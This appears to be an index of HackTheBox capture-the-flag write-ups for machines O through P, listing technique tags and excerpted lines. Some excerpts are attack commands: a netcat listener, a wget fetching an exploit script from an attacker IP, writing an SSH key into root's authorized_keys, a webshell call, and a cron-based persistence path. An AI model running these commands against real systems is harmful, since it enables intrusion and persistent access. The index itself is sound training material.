  - `OpenNetAdmin 18.1.1 - Command Injection Exploit (Metasploit) | exploits/php/webapps/47772.rb`
  - `/opt/john/run/john`
  - `shows two ports open, SSH on 22 and HTTP on 80:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## OpenKeyS
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/12/12/htb-openkeys.html
- Techniques indexées : vim, bsd, openbsd, gobuster, php, auth-userokay, cve-2019-19521, cve-2019-19520
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-26 12:44 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-26 12:48 EDT`
  - `CVE-2019-19521 is an authentication-bypass vulnerability in OpenBSD’s authentication system that`
  - `I tried intercepting a login POST with Burp and adding a cookie so that the request looked like:`
  - `openbsd-authroot (CVE-2019-19520 / CVE-2019-19522)`
  - `This file shows the user, the hash algorithm, the sequence number, the seed to be used with the hash, and the next result.`
  - `'Cookie: test=cookie'`
  - `COOKIE[test]: cookie`

## OpenSource
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/10/08/htb-opensource.html
- Techniques indexées : upload, source-code, git, git-hooks, flask, directory-traversal, file-read, flask-debug
  - `drwx------ 2 git git 4096 May 4 16:35 .ssh`
  - `2022/09/30 13:19:01 CMD: UID=0 PID=18967 | /usr/lib/git-core/git-remote-http origin http://opensource.htb:3000/dev01/home-backup.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-29 19:10 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-29 19:12 UTC`
  - `. .. app build-docker.sh config Dockerfile .git`
  - `I’ll set Burp to intercept, and upload this file. I’ll verify the new route is there, and modify the`
  - `drwxr-xr-x 3 git git 4096 May 4 16:35 .`
  - `-rw-r--r-- 1 git git 112 Apr 27 20:32 .gitconfig`

## Ophiuchi
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/07/03/htb-ophiuchi.html
- Techniques indexées : ubuntu, yaml, tomcat, java, java-jar, deserialization, gobuster, marshalsec
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-14 13:22 EST`
  - `into my directory hosted by the Python webserver, and send the payload:`
  - `sudo nc -lnvp 443`
  - `found two open TCP ports, SSH (22) and HTTP (8080):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.45 seconds`

## Optimum
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/17/htb-optimum.html
- Techniques indexées : windows, httpfileserver, hfs, searchsploit, cve-2014-6287, nishang, winpeas, watson
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-13 21:58 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-13 21:59 EST`
  - `# Usage : python3 Exploit.py <RHOST> <Target RPORT> <Command>`
  - `Title : Font Driver Buffer Overflow`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.42 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Ouija
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/05/18/htb-ouija.html
- Techniques indexées : feroxbuster, burp, burp-proxy, subdomain, gitea, haproxy, cve-2021-40346, request-smuggling
  - `python exploit.py /root/.ssh/authorized_keys`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-12 21:22 EDT`
  - `So to use the token, I need to take the identifier, convert it to hex, and the base64 (something no reasonable programmer would ever do, but ok).`
  - `It takes a SHA256 hash of an unknown key plus the identifier and returns the hex hash. Without knowing the`
  - `python exploit.py /tmp/0xdf`
  - `finds three open TCP ports, SSH (22) and HTTP (80, 3000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Outbound
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/15/htb-outbound.html
- Techniques indexées : assume-breach, ubuntu, netexec, roundcube, cve-2025-49113, deserialization, php, php-deserialization
  - `git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-11 17:03 UTC`
  - `netexec ssh <IP>`
  - `Searching for “roundcube cve rce 1.6.10” finds a lot of references to CVE-2025-49113:`
  - `Cloning into 'CVE-2025-49113-exploit'...`
  - `### Roundcube ≤ 1.6.10 Post-Auth RCE via PHP Object Deserialization [CVE-2025-49113]`
  - `Python 3.12.3 (main, Aug 14 2025, 17:47:21) [GCC 13.3.0] on linux`
  - `PHP Exploit Payload`

## Outdated
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/12/10/htb-outdated.html
- Techniques indexées : windows, domain-controller, crackmapexec, smbclient, cve-2022-30190, folina, swaks, phishing
  - `CVE-2022-29130 - RCE in LDAP. At the time of release, I can’t find any POCs for this exploit.`
  - `CVE-2022-29110 - RCE in Excel. At the time of release, I can’t find any POCs for this exploit, and there’s no indication that Excel is installed on the box.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-21 22:35 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-21 22:40 UTC`
  - `It’s important to note that the payload must be padded out to larger than 4096 bytes to bypass user activity.`
  - `I’ll generate this payload and save it into a file I’ll then serve with Python’s webserver.`
  - `. There’s also a Python version of the exploit,`
  - `Nmap scan report for dc.outdated.htb (<IP>)`

## Overflow
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/09/htb-overflow.html
- Techniques indexées : ubuntu, cookies, padding-oracle, python, feroxbuster, padbuster, vhosts, sqli
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-27 16:06 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-27 16:08 EDT`
  - `I’ll also notice that the cookie is different each time I log in as the same user. It’s likely that the cookie is using an IV for the encryption.`
  - `with a modified cookie, it breaks. Here I deleted the last character of the cookie, and it returns:`
  - `I’ll send that request over to Burp Repeater, and play with it a bit. Changing the name from admin to 0xdf just returned a blank payload.`
  - `. I’ll save the clean (no SQL injection) request to a file from Burp with right-click “Copy to file”. Now I can give that to`
  - `sqlmap identified the following injection point(s) with a total of 67 HTTP(s) requests:`
  - `on CVE-2021-22204, an RCE vulnerability in`

## Overgraph
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/08/06/htb-overgraph.html
- Techniques indexées : wfuzz, vhosts, feroxbuster, graphql, angularjs, otp, nosql-injection, graphql-playground
  - `On logging in, the site assigns a JWT token as a Cookie that’s named`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-26 19:16 UTC`
  - `I’m going to need an admin token to upload.`
  - `I’ll try a template injection payload like`
  - `python /opt/FFmpeg-HLS-SSRF/server.py`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Oz
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/01/12/htb-oz.html
- Techniques indexées : api, sqli, hashcat, ssti, jinja2, payloadsallthethings, docker, container
  - `The best way to quickly validate that is a JWT and see what it contains is to go to http://jwt.io, and input the cookie:`
  - `/opt/JohnTheRipper/run/john jwt.john`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-02 14:09 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-02 14:13 EDT`
  - `SSTI –> RCE –> root Shell on tix-app`
  - `If user input can make the template rendering engine do something unintended, that’s where the exploit comes in. Portswigger (the makers of burp) have a`
  - `I’ll grab my cookie, and move over to curl to test:`
  - `A bridge network is a network that can be used to isolate certain docker hosts from other docker hosts. From the`

## Pandora
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/21/htb-pandora.html
- Techniques indexées : feroxbuster, vhosts, snmp, snmpwalk, snmpbulkwalk, mibs, python, python-dataclass
  - `for CVE-2021-32099 (the SQL injection used above) shows this payload:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-18 19:51 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-18 20:10 UTC`
  - `at this and it finds UNION injection but decides it can’t exploit it. It does find boolean, error-based, and time-based injections:`
  - `sqlmap identified the following injection point(s) with a total of 334 HTTP(s) requests:`
  - `RCE #1: CVE-2020-13851`
  - `RCE #2: Admin Upload`
  - `Upload Webshell`

## Paper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/06/18/htb-paper.html
- Techniques indexées : feroxbuster, wfuzz, vhosts, wordpress, wpscan, rocket-chat, cve-2019-17671, directory-traversal
  - `Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt`
  - `CVE-2021-3156 is a heap-based buffer overflow vulnerability in`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-04 17:59 UTC`
  - `wpscan --url http://office.paper --api-token $WPSCAN_API`
  - `crackmapexec ssh <IP>`
  - `Linux version 4.18.0-348.7.1.el8_5.x86_64 (mockbuild@kbuilder.bsys.centos.org) (gcc version 8.5.0 20210514 (Red Hat 8.5.0-4) (GCC)) #1 SMP Wed Dec 22 13:25:12 UTC 2021`
  - `wget <IP>/cve-2021-3650.sh`
  - `finds three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`

## Passage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/06/htb-passage.html
- Techniques indexées : cutenews, webshell, upload, searchsploit, github, source-code, base64, penglab
  - `Towards the bottom there’s an avatar upload. If I try to upload PHP code like a simple webshell named`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-09-08 15:03 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-09-08 15:04 EDT`
  - `Upload Webshell`
  - `to pull the email and hash, and then printing the result if there’s a hash. Here is it with whitespace added for readability:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Patents
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/16/htb-patents.html
- Techniques indexées : upload, libreoffice, office, xxe, gobuster, docx, custom-folder, sans-holiday-hack
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-11 06:49 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-11 06:52 EST`
  - `The “Upload patent” link presents a form to upload a docx file:`
  - `Entity parsing hints strongly towards an XML external entity (XXE) injection attack.`
  - `Directory Traversal / LFI`
  - `The release notes talked about this page being vulnerable to directory traversal and local file inclusion (LFI). I immediately tried`
  - `Looking through the logs, I see it generates errors whenever I threw my XXE payload at the site:`
  - `I uploaded my XXE payload via`

## PC
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/10/07/htb-pc.html
- Techniques indexées : ubuntu, grpc, grpcurl, sqlite, sqli, sqli-sqlite, pyload, cve-2023-0297
  - `is a download manager written in Python. Searching for “pyload exploit” returns a bunch of references to CVE-2023-0297, a command injection vulnerability in PyLoad:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-24 16:05 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-24 16:06 EDT`
  - `There is a JSON Web Token (JWT) in the response trailers section.`
  - `finds two open TCP ports, SSH (22) and something unknown (50051):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.48 seconds`

## Perfection
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/07/06/htb-perfection.html
- Techniques indexées : ubuntu, ruby, ruby-sinatra, ruby-webrick, ssti, ssti-ruby, feroxbuster, newline-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-25 12:52 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-25 13:13 EDT`
  - `That suggests it’s a SHA256 hash (or SHA2-256). It could also be a SHA3-256 hash, or some other more obscure types. I’ll start with SHA2.`
  - `hashcat susan.hash`
  - `The following 8 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `looks a lot like the SSTI payload I used above. In this case, this is done securely.`
  - `The vulnerability lies in how it handles the valid submission. That’s why I had to use newline injection to trick the regex into letting non-alphanumeric characters in.`

## PermX
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/11/02/htb-permx.html
- Techniques indexées : ubuntu, ffuf, subdomain, feroxbuster, chamilo, php, cve-2023-31803, webshell
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-06 21:38 EDT`
  - `sudo apt-get install apache2 mysql-server php libapache2-mod-php php-gd php-intl php-curl php-json php-mysql php-zip composer`
  - `sudo apt-get install git`
  - `git clone -b 1.11.x --single-branch https://github.com/chamilo/chamilo-lms.git chamilo-1.11`
  - `- commit your changes locally and merge (use "git commit" and then "git pull")`
  - `allows a “stored cross-site scripting attack” to lead to remote code execution (RCE) via a webshell.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Perspective
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/10/15/htb-perspective.html
- Techniques indexées : windows, iis, aspx, dotnet, feroxbuster, web.config, shtml, upload
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-30 20:34 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-30 20:35 UTC`
  - `Client-side JavaScript prevents sending SQL injection payloads via the browser, so I’ll send the POST request over to Burp Repeater and try some basic attacks, but nothing works.`
  - `--upayload=VALUE the unsigned LosFormatter payload in (base64`
  - `It contains a SSH key pair, and I can use it to get a better shell with SSH:`
  - `It seems to generate the same token each time. I’ll try registering a new user, and following the path, and the token does change, but also the start is still the same:`
  - `, if I can control the token (which I now can via the padding oracle attack), it seems likely that there’s a command injection vulnerability in how`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Phantom
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/19/htb-phantom.html
- Techniques indexées : vulnlab, netexec, netexec-hosts, email-attachment, rid-cycle, netexec-rid-brute, password-spray, kerbrute
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-14 18:47 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-14 18:50 UTC`
  - `BloodHound-CE Docker`
  - `to get a shell. I’ll DCSync to dump the Administrator user’s hash:`
  - `Should you need to crack a hash, use a short custom wordlist based on company name & simple mutation rules commonly seen in real life passwords (e.g. year & a special character).`
  - `Nmap scan report for <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 55.38 seconds`

## Phoenix
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/06/25/htb-phoenix.html
- Techniques indexées : wordpress, wpscan, wp-pie-register, wp-asgaros-forum, sqli, injection, time-based-sqli, sqlmap
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-24 20:44 UTC`
  - `sqlmap identified the following injection point(s) with a total of 481 HTTP(s) requests:`
  - `Dump Phoenix / John Smith Hash`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `/opt/hashcat-6.2.5/hashcat.bin hashes.txt /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Usage: python3 exploit.py [target url] [php file]`
  - `Ex: python3 exploit.py https://example.com ./shell.(php4/phtml)`

## Photobomb
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/02/11/htb-photobomb.html
- Techniques indexées : bash, bash-test, feroxbuster, image-magick, command-injection, injection, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-04 20:04 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-04 20:05 UTC`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.21 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Pikaboo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/12/04/htb-pikaboo.html
- Techniques indexées : debian, feroxbuster, off-by-slash, lfi, log-poisoning, perl-diamond-injection, perl, open-injection
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-17 15:10 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-17 15:13 EDT`
  - `indicates a hash table (like a Python dictionary, like`
  - `, which indicates the rest of the string is a salted SHA1 hash of the password in base64:`
  - `found three open TCP ports, FTP (21), SSH (22), and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## PikaTwoo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/09/htb-pikatwoo.html
- Techniques indexées : debian, express, feroxbuster, modsecurity, waf, apisix, uri-blocker-apisix, openstack
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-08-25 14:17 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-08-25 14:19 EDT`
  - `be SQL injection. I’ll see if I get back a “valid” message with an injection:`
  - `. If it is, it checks if there’s a cookie that matches a regex (I’ll use`
  - `# exploit PHP local file inclusion (LFI) via nginx's client body buffering assistance`
  - `python rce.py`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Pilgrimage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/11/25/htb-pilgrimage.html
- Techniques indexées : debian, git, git-dumper, feroxbuster, cve-2022-44268, image-magick, pngcrush, sqlite
  - `python CVE-2022-44268/CVE-2022-44268.py`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-21 14:25 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-21 14:44 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-21 15:37 EST`
  - `has a nice Python version of the exploit. I run it once to create a malicious image, and then again pointing at the image on the site to get the results:`
  - `python CVE-2022-44268.py`
  - `File "/home/oxdf/hackthebox/pilgrimage-<IP>/CVE-2022-44268/CVE-2022-44268.py", line 48, in <module>`
  - `File "/home/oxdf/hackthebox/pilgrimage-<IP>/CVE-2022-44268/CVE-2022-44268.py", line 17, in main`

## Pit
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/25/htb-pit.html
- Techniques indexées : centos, udp, snmp, feroxbuster, snmpwalk, seeddms, cve-2019-12744, exploit-db
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-14 09:35 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-14 09:41 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-14 11:01 EDT`
  - `fix for CVE-2019-12744 (Remote Command Execution through unvalidated file upload), add .htaccess file to data directory, better documentation for installing seeddms`
  - `. Basically it says to upload a webshell and then find it at`
  - `I’ll upload my favorite simple PHP webshell:`
  - `lrwxrwxrwx. 1 root root 22 May 10 10:56 /bin/nc -> /etc/alternatives/nmap`
  - `'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" | tee /root/.ssh/authorized_keys && echo "it worked!"'`

## PivotAPI
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/06/htb-pivotapi.html
- Techniques indexées : windows, active-directory, exiftool, as-rep-roast, getuserspns, hashcat, mssql, mssqlclient
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-29 16:28 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-29 16:30 EDT`
  - `/usr/share/doc/python3-impacket/examples`
  - `bloodhound-python`
  - `upload {local} {remote} - upload a local file to a remote path (OLE required)`
  - `proxychains nmap`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-29 17:26 EDT`
  - `git clone https://github.com/PowerShellMafia/PowerSploit.git`

## Planning
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/13/htb-planning.html
- Techniques indexées : assume-breach, ffuf, subdomain, grafana, nginx, ubuntu, cve-2024-9264, sqli
  - `variable, then I can exploit a SQL injection vulnerability to get RCE.`
  - `Exploit for Grafana post-auth file-read and RCE (CVE-2024-9264).`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-10 19:05 UTC`
  - `netexec ssh <IP>`
  - `git clone https://github.com/nollium/CVE-2024-9264`
  - `netexec ssh planning.htb`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Player
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/01/18/htb-player.html
- Techniques indexées : vhosts, ssh, searchsploit, wfuzz, burp, jwt, codiad, bfac
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-08 01:13 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-08 01:15 EDT`
  - `ssh-keyscan <IP> | ssh-keygen`
  - `The newer SSH has user enumeration and authenticated Command Injection:`
  - `\Firebase\JWT\JWT`
  - `If the cookie isn’t there, it creates the token using the welcome`
  - `I’ll use my cookie manager to change out the cookie, and enter anything for “email”, hit submit, and I ended up at`
  - `The site is an upload site. When I upload something via the form, it is sent via HTTP POST to`

## PlayerTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/27/htb-playertwo.html
- Techniques indexées : vhosts, gobuster, wfuzz, twirp, proto3, api, totp, signing
  - `The script is getting a private SSH key ostensibly to get to AWS. I can exploit this further to leak the root flag, which I’ll show in`
  - `Since I think this is likely a heap exploit, I have a way that I like to debug. I’ll create a Python script using PwnTools (for Python3 this fork works well:`
  - `python3 -m pip install --upgrade git+https://github.com/Gallopsled/pwntools.git@dev3`
  - `This allows me to upload a webshell inside an archive. For example, I’ll create an archive with a folder with a webshell:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-20 06:45 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-20 06:46 EST`
  - `On hitting upload, I get a series of pop-ups. It’s made to look like the server is taking steps, but really, looking in Burp, I see it all came as one response to the POST:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-24 06:30 EST`

## Poison
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/09/08/htb-poison.html
- Techniques indexées : log-poisoning, lfi, webshell, vnc, oscp-like-v2, oscp-like-v1
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-09-07 19:26 EDT`
  - `<IP> - - [19/Mar/2018:13:28:50 +0100] "GET /HNAP1 HTTP/1.1" 404 203 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `scan of the box shows ssh (22) and web (80) open.`
  - `nmap/initial <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 7.2 (FreeBSD 20161230; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Pollution
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/07/01/htb-pollution.html
- Techniques indexées : debian, redis, redis-cli, feroxbuster, ffuf, subdomain, mybb, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-27 17:47 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-27 17:49 EDT`
  - `/opt/ffuf/ffuf`
  - `To merge this into the existing payload, I’ll send this POST to Burp Repeater and just add the middle three lines:`
  - `This is successful XXE injection.`
  - `Looking at the next few payloads, I’ll build a payload that will load a DTD (Document Type Definition) file from my server. I’ll simply change the previous payload to request from`
  - `hashcat developers_group.hash /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`

## Popcorn
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/23/htb-popcorn.html
- Techniques indexées : ubuntu, karmic, gobuster, torrent-hoster, filter, webshell, php, upload
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-21 11:36 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-21 11:37 EDT`
  - `curl http://<IP>/torrent/upload/0ba973670d943861fb9453eecefd3bf7d3054713.php?cmd`
  - `Exploit-DB exploit`
  - `.ssh/id_rsa.pub .ssh/authorized_keys`
  - `I gave the box a reset, re-uploaded a webshell, got a shell, with pty. Then I uploaded the script using a Python webserver (`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`

## Postman
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/03/14/htb-postman.html
- Techniques indexées : webmin, redis, ssh, john, credentials, cve-2019-12840, metasploit, oscp-like-v2
  - `/opt/john/run/john id_rsa_postman_matt.john`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-04 06:47 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-04 06:48 EST`
  - `On first seeing Redis listening, I came across this exploit to get RCE in Metasploit:`
  - `shows four ports, HTTP (TCP 80, 10000), SSH (TCP 22) and Redis (TCP 6379):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Pov
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/06/08/htb-pov.html
- Techniques indexées : subdomain, ffuf, aspx, feroxbuster, viewstate, file-read, directory-traversal, deserialization
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-03 12:50 EDT`
  - `and host it with a Python webserver on my host. Then I can upload it to Pov:`
  - `. I’ll serve it with Python and upload it to`
  - `I’ll host it with a Python webserver and upload it and import it to my current session:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.62 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.83 seconds`

## Precious
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/05/20/htb-precious.html
- Techniques indexées : subdomain, ffuf, ruby, phusion, passenger, nginx, exiftool, pdfkit
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-17 12:53 EDT`
  - `has a really nice and succinct example of a payload that can be used to exploit YAML deserialization in Ruby. It’s based on this`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.91 seconds`
  - `22/tcp open ssh OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Pressed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/03/htb-pressed.html
- Techniques indexées : wordpress, uhc, burp, wpscan, totp, 2fa, xml-rpc, python
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-31 13:09 EST`
  - `\Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-31 13:09 EST`
  - `I want a script to more easily interact with the webshell, so I’ll write a quick curl command and wrap that into a`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.60 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Previous
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/10/htb-previous.html
- Techniques indexées : ubuntu, nginx, feroxbuster, next-js, wappalyzer, javascript, cve-2025-29927, auth-bypass
  - `/etc/cron.d/pwn docker/previous/public/examples/pwn`
  - `~ destination_path = "/home/jeremy/docker/previous/public/examples/hello-world.ts" -> "/home/jeremy/docker/previous/public/examples/pwn" # forces replacement`
  - `~ id = "/home/jeremy/docker/previous/public/examples/hello-world.ts" -> "/home/jeremy/docker/previous/public/examples/pwn"`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-03 04:53 UTC`
  - `netexec ssh previous.htb`
  - `docker/docker-compose.yml`
  - `~ destination_path = "/home/jeremy/docker/previous/public/examples/hello-world.ts" -> "/home/jeremy/docker/previous/public/examples/flag" # forces replacement`
  - `~ id = "/home/jeremy/docker/previous/public/examples/hello-world.ts" -> "/home/jeremy/docker/previous/public/examples/flag"`

## Previse
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/01/08/htb-previse.html
- Techniques indexées : execute-after-redirect, burp, burp-repeater, source-code, php, injection, command-injection, path-hijack
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-16 07:49 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-16 07:53 EDT`
  - `By default, Burp intercept only stops requests, not responses. To see the root page, I’ll turn on Server Response Interception in Burp Proxy, and then turn Intercept On:`
  - `I’ll put the hash into a file and feed it to Hashcat. Based on the`
  - `. My final payload puts the SQL injection into the`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Principal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/30/htb-principal.html
- Techniques indexées : ubuntu, spring-boot, pac4j, java, javascript, jwt, jwks, feroxbuster
